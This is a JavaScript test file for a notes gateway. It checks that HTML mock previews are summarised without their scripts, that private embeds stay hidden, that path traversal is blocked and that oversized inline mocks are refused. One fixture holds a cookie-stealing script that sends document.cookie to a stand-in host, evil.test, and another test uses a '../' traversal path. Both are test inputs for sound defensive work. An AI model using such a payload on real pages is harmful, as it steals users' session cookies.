/**
 * Live mocks through the gateway (`docs/decisions/app-and-console/live-mocks.md`): the 50 KB refusal on every
 * write path, the stubs `read_note` gives per mock, and that a mock the reader may not open is never quoted.
 *
 * Sabotage record (temporary local edits, reverted; the named cases failed each time):
 * 1. `mockEmbedLines` reading a file embed without asking `canSee`: "a private embed is never quoted…" fails.
 * 2. `htmlFences` counting an unclosed fence as a mock: "an unclosed fence is code…" fails.
 * 3. The `inlineMockRefusal` line removed from `writeNote`: "an inline mock over 50 KB is refused through MCP…" fails.
 */

import assert from "node:assert/strict";
import { test } from "node:test";

import { toolReadNote } from "../src/tools/notes/read.js";
import { toolWriteNote } from "../src/tools/notes/write.js";
import { parsePrivacyManifest } from "../src/privacy/engine.js";
import { APP_SAVES_FLAG, handleNoteWrite } from "../src/live/noteWriteRoute.js";
import mocks from "../../../packages/shared/src/htmlMocks.cjs";

const MANIFEST =
  "<!-- BEGIN BRAIN PRIVACY RULES -->\n\n```yaml\ndefault_visibility: private\n\n" +
  "folder_defaults:\n  projects: team\n  projects/secret: private\n```\n\n<!-- END BRAIN PRIVACY RULES -->\n";
const { rules, overrides } = parsePrivacyManifest(MANIFEST);

const SECRET_SCRIPT = "fetch('https://evil.test/' + document.cookie)";
const MOCK = `<!doctype html><title>Sign up</title><style>.x{color:red}</style><h1>Create account</h1><p>Email &amp; password</p><script>${SECRET_SCRIPT}</script>`;

/** A bucket with nothing but `get` and `head`, which is all a read of these notes asks. */
function storeWith(files) {
  const map = new Map(Object.entries(files));
  const object = (key) => {
    const body = map.get(key);
    return body === undefined ? null : { key, etag: `e-${key}`, size: new TextEncoder().encode(body).byteLength, text: async () => body };
  };
  return {
    files: map,
    get: async (key) => object(key),
    head: async (key) => object(key),
    list: async () => ({ objects: [], truncated: false }),
  };
}

const readText = (result) => result.content.map((part) => part.text).join("\n");
const header = (text) => text.slice(0, text.indexOf("\n\n"));
const body = (text) => text.slice(text.indexOf("\n\n") + 2);

test("an inline mock is one header line: name, size, title and visible text, never its script", async () => {
  const note = `# App\n\n\`\`\`html-preview\n${MOCK}\n\`\`\`\n\n## After\n`;
  const store = storeWith({ "projects/app.md": note });
  const answer = readText(await toolReadNote(store, "team", rules, overrides, "projects/app.md"));
  const head = header(answer);
  assert.match(head, /^mock: inline #1 \(line 3, pins name it inline:1\), [\d.]+ (KB|B), title "Sign up", text "Create account Email & password"$/m);
  assert.ok(!head.includes("fetch("), "no script in the stub");
  assert.ok(!head.includes(".x{"), "no style in the stub");
  // The body is still the note, byte for byte, so a client that edits and writes it back keeps the mock.
  assert.equal(body(answer), note);
});

test("a plain html fence is quoted code, not a mock", async () => {
  const note = "# Snippet\n\n```html\n<b>bold</b>\n```\n";
  const answer = readText(await toolReadNote(storeWith({ "projects/s.md": note }), "team", rules, overrides, "projects/s.md"));
  assert.ok(!answer.includes("mock:"));
});

test("an unclosed fence is code: it is not a mock and the headings after it are still the note's", () => {
  const note = "# Top\n\n```html-preview\n<h1>half typed</h1>\n\n## Still here\n\n### And here\n";
  assert.deepEqual(mocks.htmlFences(note).map((fence) => fence.closed), [false]);
  assert.equal(mocks.oversizedInlineMocks(`${note}${"x".repeat(60 * 1024)}`).length, 0);
  // A later closed mock is counted from 1, untouched by the unclosed one... which only ends at the end of the note.
  const closed = "```html-preview\n<p>a</p>\n```\n\n## Heading\n";
  assert.deepEqual(mocks.htmlFences(closed).map(({ index, closed: done }) => [index, done]), [[1, true]]);
  assert.ok(closed.slice(mocks.htmlFences(closed)[0].to).includes("## Heading"));
});

test("a file embed beside the note is described, and named in full to read it whole", async () => {
  const note = "# App\n\n![[mock.html]]\n";
  const store = storeWith({ "projects/app.md": note, "projects/mock.html": MOCK });
  const head = header(readText(await toolReadNote(store, "team", rules, overrides, "projects/app.md")));
  assert.match(head, /^mock: mock\.html \(projects\/mock\.html\), [\d.]+ (KB|B), title "Sign up", text "Create account Email & password"; read it whole with read_note$/m);
  assert.ok(!head.includes(SECRET_SCRIPT));
  // Asked for explicitly, the whole file is the answer.
  const whole = readText(await toolReadNote(store, "team", rules, overrides, "projects/mock.html"));
  assert.ok(body(whole).includes(SECRET_SCRIPT));
});

test("a missing embed is a named gap", async () => {
  const store = storeWith({ "projects/app.md": "# App\n\n![[gone.html]]\n" });
  const head = header(readText(await toolReadNote(store, "team", rules, overrides, "projects/app.md")));
  assert.match(head, /^embed not read: gone\.html$/m);
});

test("a private embed is never quoted to a reader who may not open it, and reads exactly like a missing one", async () => {
  const note = "# App\n\n![[projects/secret/plan.html]]\n\n![[projects/secret/none.html]]\n";
  const store = storeWith({ "projects/app.md": note, "projects/secret/plan.html": "<title>Layoffs</title><p>Q3 cuts</p>" });
  const asked = [];
  const get = store.get;
  store.get = async (key) => (asked.push(key), get(key));
  const head = header(readText(await toolReadNote(store, "team", rules, overrides, "projects/app.md")));
  assert.ok(!head.includes("Layoffs") && !head.includes("Q3"), "nothing of the private file");
  assert.match(head, /^embed not read: projects\/secret\/plan\.html$/m);
  assert.match(head, /^embed not read: projects\/secret\/none\.html$/m);
  assert.ok(!asked.includes("projects/secret/plan.html"), "the private file's bytes are never fetched");
  // Its owner sees it.
  const owner = header(readText(await toolReadNote(store, "private", rules, overrides, "projects/app.md")));
  assert.match(owner, /title "Layoffs"/);
});

test("an embed that climbs out of the workspace is not followed", () => {
  assert.equal(mocks.embedPath("projects/app.md", "../secret.html"), null);
  assert.equal(mocks.embedPath("projects/app.md", "a/./b.html"), null);
  assert.equal(mocks.embedPath("projects/app.md", "mock.html"), "projects/mock.html");
  assert.equal(mocks.embedPath("app.md", "mock.html"), "mock.html");
  assert.equal(mocks.embedPath("projects/app.md", "other/m.html"), "other/m.html");
});

test("an inline mock over 50 KB is refused through MCP, naming the one call that fixes it", async () => {
  const big = `# App\n\n\`\`\`html-preview\n<p>${"y".repeat(51 * 1024)}</p>\n\`\`\`\n`;
  const store = storeWith({});
  const result = await toolWriteNote(store, "private", rules, overrides, { path: "projects/app.md", content: big });
  assert.equal(result.isError, true);
  const said = readText(result);
  assert.match(said, /html-preview block at line 3 is 52 KB/);
  assert.match(said, /Move this to a separate \.html file and embed it with !\[\[name\.html\]\]/);
  assert.equal(store.files.size, 0, "nothing was written");
  // Just under the limit is an ordinary note; a plain html fence is quoted code and has no limit of its own.
  assert.equal(mocks.inlineMockRefusal(`\`\`\`html-preview\n${"y".repeat(50 * 1024)}\n\`\`\`\n`), null);
  assert.equal(mocks.inlineMockRefusal(`\`\`\`html\n${"y".repeat(60 * 1024)}\n\`\`\`\n`), null);
  // Bytes, not characters: 20,000 three-byte characters are 60,000 bytes.
  assert.notEqual(mocks.inlineMockRefusal(`\`\`\`html-preview\n${"€".repeat(20_000)}\n\`\`\`\n`), null);
});

test("the app's save refuses an oversized inline mock in the same words, before anything is read", async () => {
  const session = { scope: "private", scopes: ["context:read", "context:write"], grantedGroups: new Set(), workspaceId: "w1", actorClientId: "context_console", flags: [APP_SAVES_FLAG] };
  const store = { objectReading: { client: {}, home: "object", behind: false }, get: async () => assert.fail("read for a refused save") };
  const text = `# App\n\n\`\`\`html-preview\n${"z".repeat(51 * 1024)}\n\`\`\`\n`;
  const request = new Request("https://gateway.test/files/write", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ workspaceId: "w1", path: "projects/app.md", text }) });
  const response = await handleNoteWrite(request, store, session);
  assert.equal(response.status, 422);
  const answer = await response.json();
  assert.equal(answer.code, "MOCK_TOO_LARGE");
  assert.equal(answer.message, mocks.inlineMockRefusal(text));
});

test("describeHtml keeps words and drops script, style, comments and tags", () => {
  const { title, text } = mocks.describeHtml("<!-- note --><head><script>x()</script></head><h1>Hi &lt;there&gt;</h1><svg><text>chart</text></svg><p>One&#32;two</p>");
  assert.equal(title, "Hi <there>");
  assert.equal(text, "Hi <there> One two");
});
